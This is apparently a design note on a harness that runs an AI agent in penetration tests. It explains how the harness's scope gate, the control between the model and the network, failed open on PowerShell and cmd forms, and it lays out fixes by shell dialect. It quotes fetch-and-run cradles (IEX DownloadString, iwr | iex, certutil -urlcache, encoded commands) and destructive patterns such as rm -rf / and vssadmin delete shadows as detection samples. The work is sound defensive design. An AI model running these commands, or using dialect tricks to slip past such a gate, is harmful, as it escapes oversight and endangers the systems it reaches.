# Not every shell is bash

Two different shells are in play and the harness conflates them.

```
  THE ATTACK HOST'S SHELL        pi's `bash` tool. Ours. Assumed Linux, which
                                 is a standing assumption that was never
                                 written down. If the harness is ever run on
                                 macOS or Windows, the destructive patterns
                                 and the path handling are wrong.

  THE TARGET'S SHELL             reached through a reverse shell, WinRM, SSH,
                                 an SMB exec, or a web shell. Whatever the
                                 target runs: PowerShell 5.1 or 7, cmd, bash,
                                 sh, zsh with BSD userland, busybox on an
                                 appliance. Nothing is assumed and nothing is
                                 handled.
```

Almost every defect below is about the second one, and the first is a declared
assumption rather than a bug -- but it has to be declared.

## 1. The safety hole, measured

Before the fix in this commit, the scope gate recognised indirection only in
POSIX shells. The Windows equivalents resolved to `untargeted`, which is
ALLOWED, while their shell counterparts resolved to `unverifiable`, which is
blocked:

```
  untargeted    powershell -enc SQBFAFgAKABOAGUAdwAtAE8AYg...
  untargeted    powershell -c "IEX (New-Object Net.WebClient).DownloadString($u)"
  untargeted    powershell -c "iwr $target/a.ps1 | iex"
  untargeted    certutil -urlcache -split -f %URL% out.exe
  untargeted    cmd /c "for /f %i in (hosts.txt) do @ping -n 1 %i"
  untargeted    copy \\dc01\sysvol\x.ps1 .
  ----
  unverifiable  base64 -d p.b64 | sh
```

A gate that knows one dialect fails OPEN on every other, and this is the layer
that may not. `iex` and `Invoke-Expression` are this dialect's `eval`;
`FromBase64String` is its `base64 -d`; `%VAR%` is its `$VAR`; `certutil
-urlcache`, `bitsadmin` and `mshta` are its `curl | sh`. A UNC path is a
destination in a position no URL rule looks at -- an ADDRESS there was caught by
the IPv4 safety net and a NAME was invisible.

Both are closed now, with the cases in `test/scope.test.ts`. The rest of this
document is not.

## 2. What is still wrong, by layer

```
  THE TOKENIZER
      src/shlex.ts is POSIX word splitting, which is correct for the attack
      host and wrong for target-side text. PowerShell escapes with a BACKTICK,
      takes a literal single-quoted string where '' is an escaped quote,
      subexpressions are $( ) and @( ) and &{ }, and splatting is @args. cmd
      escapes with ^ and expands %VAR% and !VAR! under delayed expansion. The
      scope extractor reads tokens out of all of it with bash's rules, so a
      quoted destination can land in the wrong token.

  DESTRUCTIVE PATTERNS
      HOST_DESTRUCTIVE is POSIX only -- rm -rf /, mkfs, dd of=/dev/, shred,
      iptables -F, shutdown, userdel, truncate /var/log. That is correct for a
      Linux attack host and nothing else. TARGET_DESTRUCTIVE does carry Windows
      forms (net user /delete, Remove-Item -Recurse -Force, vssadmin delete
      shadows, wevtutil cl, cipher /w, format) and carries no macOS ones:
      diskutil eraseDisk, rm -rf /System/Volumes/Data, launchctl unload,
      spctl --master-disable.

  THE PROSE EXEMPTION
      describing.ts strips heredoc bodies fed to cat/tee/printf/echo.
      PowerShell's here-string is @" ... "@ and its writers are Set-Content,
      Out-File and Add-Content; verdicts.MEMORY matches >> and `tee -a`. So a
      memory write performed in the other dialect is not exempt, and a
      here-string body is scanned as if it were commands.

  SURFACE LABELS
      config/surfaces.toml [match] names Linux-side tools. Commands run ON a
      Windows target read Get-ChildItem, whoami /priv, reg query, wmic,
      Get-ADUser, Get-LocalGroupMember -- and match nothing, so they land in
      `other`. `other` is SUBTRACTED before complexity is scored, so a Windows
      post-exploitation phase scores LOW complexity, which scales the
      per-hypothesis budget DOWN on the target type whose surfaces cannot be
      named. That is the same defect that was found and fixed for Linux
      privilege escalation, unfixed on the other side.

  OUTCOME CLASSIFICATION
      The `tooling` rule is bash: `command not found`, a Python traceback,
      `segmentation fault`. Windows says `is not recognized as an internal or
      external command` and `The term '...' is not recognized as the name of a
      cmdlet`, and PowerShell errors carry CategoryInfo and
      FullyQualifiedErrorId. None of those match, so a Windows tooling failure
      exits 0 with output and lands in `ran-clean` -- counted as an experiment
      that ran, which is exactly the measurement defect the evidence axis
      exists to prevent, reintroduced on the other platform.

      The same applies to the refusal side: `Access to the path ... is denied`,
      `UnauthorizedAccessException`, and `Access is denied.` from cmd are
      mechanism refusals and match nothing.

  PATHS
      The control-file check and the run-directory containment check (Phase 1)
      compare POSIX prefixes. Windows adds backslashes, drive letters, UNC
      roots, 8.3 short names, and case-insensitive comparison; macOS adds a
      case-insensitive filesystem by default. A containment check that does not
      resolve those is decorative on anything but Linux.

  NO-PTY
      `inconclusive / no-pty` matches termios errors and `not a tty`. The
      Windows equivalent is not a PTY problem at all -- it is a missing
      interactive host, and the fix is different (Enter-PSSession, a proper
      WinRM channel, or ConPTY), so it needs its own class rather than being
      folded into this one.
```

## 2a. The process has to survive a target with no tooling

A dialect table is not enough, because the spread is not only in syntax. busybox
has no python and usually no `ss`; AIX has `oslevel` and BSD `ps` flags; macOS has
`sw_vers` and no `/proc`; a distroless container may have no shell at all beyond
what the exploit brought; PowerShell in Constrained Language Mode runs cmdlets and
refuses .NET type access. A process that names commands cannot generalise across
those, however many dialects its table has.

```
  WRONG                               RIGHT
  -----                               -----
  "run ss -tlnup"                     "list the listening sockets"
  the process names a COMMAND         the process names an INTENT
  one target type works               the channel resolves it to whatever
  everything else is a gap            works here, or says it cannot
```

That is the same rule the knowledge base already follows -- route by the QUESTION,
never by the service in front of you -- applied one layer down, to the commands
instead of the references.

### Probe, do not assume

One cheap probe when a channel opens, cached on the channel, re-run after a shell
upgrade because a PTY changes what works:

```
  shell          sh, ash, bash, ksh, zsh, PowerShell, cmd
  userland       GNU, BSD, busybox, Windows -- the flags differ more than the
                 commands do, and `ps aux` against `ps -ef` is the usual first
                 casualty
  interpreters   python3, python, perl, awk, or sh alone
  privilege      who we are and what we can read
  /proc          present or absent, which decides half the fallbacks
```

### An intent vocabulary, resolved per channel

The resolutions are ordered by the quality of the evidence they produce, not by
preference, and the list is short because it is keyed by QUESTION:

```
  listening sockets   ss -tlnup | netstat -tulpn | netstat -an |
                      lsof -nP -iTCP -sTCP:LISTEN | cat /proc/net/tcp |
                      Get-NetTCPConnection
  processes           ps -eo pid,user,args | ps aux | ps -ef |
                      cat /proc/*/cmdline | Get-Process | tasklist /v
  our identity        id | whoami /all | cat /proc/self/status | $env:USERNAME
  host identity       uname -a | cat /etc/os-release | sw_vers | oslevel |
                      systeminfo | ver
  interfaces          ip -o a | ifconfig -a | cat /proc/net/fib_trie |
                      Get-NetIPAddress | ipconfig /all
  routes              ip route | netstat -rn | route print
  neighbours          ip neigh | arp -an | Get-NetNeighbor | arp -a
  setuid binaries     find / -perm -4000 -type f | find / -perm -u+s -type f
```

### Canonical facts, not canonical text

`/proc/net/tcp` is hexadecimal and will never match a regex written for `LISTEN`.
So a resolution emits a NORMALISED fact rather than text to be pattern-matched,
and the harness can do that because it knows which resolution it ran.

This supersedes part of what was added for foothold enumeration: the
`listening-socket` and `host-identified` classification rules match the output of
particular commands, which is the same overfitting one layer down. They stay as a
FLOOR for a command the agent typed without declaring an intent, and the intent
layer is what covers the rest.

### "Nothing here can answer that" is a fact, not a failure

When no resolution works on a channel, that is a property of the ASSET and it is
exactly what parking a hypothesis needs: the result is inconclusive with the
missing capability named, rather than a false negative about the target. A
distroless container with no shell is not a dead end; it is a described one.

## 3. The shape of the fix

Not a dialect flag. A target does not have one shell: a Windows host reached
over WinRM answers PowerShell, the same host through an SMB exec answers cmd,
and a web shell on it may answer either. The dialect is a property of the
CHANNEL, not of the asset.

```
  DETECT, DO NOT ASK      the first command through a new channel establishes
                          the dialect from its answer, and the channel carries
                          it afterwards. `echo $0` / `$PSVersionTable` / `ver`
                          are cheap and the answers are unambiguous.

  CHANNEL IS A FIRST-CLASS THING
                          asset + how we reach it + which dialect it answers +
                          which vantage it is from. The asset map already needs
                          the first and the last (multi-host.md); the dialect
                          belongs on the same record.

  RULES CARRY A DIALECT   a classify rule, a destructive pattern and an
                          indirection form each apply to one or more dialects.
                          A rule with no dialect is a rule claiming to be
                          universal, and `permission denied` already proved
                          what happens when a rule is applied where it does not
                          belong.

  THE GATE STAYS DIALECT-BLIND WHERE IT MUST
                          scope extraction must recognise a destination in ANY
                          dialect, because an unrecognised dialect is a gap in
                          the only control standing between the model and the
                          network. Union of all dialects there, never a
                          selection.
```

The asymmetry in that last pair is the point. For SAFETY, breadth: match every
dialect's way of hiding a destination, and accept false positives. For
MEASUREMENT, precision: a rule that fires in the wrong dialect produces a wrong
number, which is worse than no number.
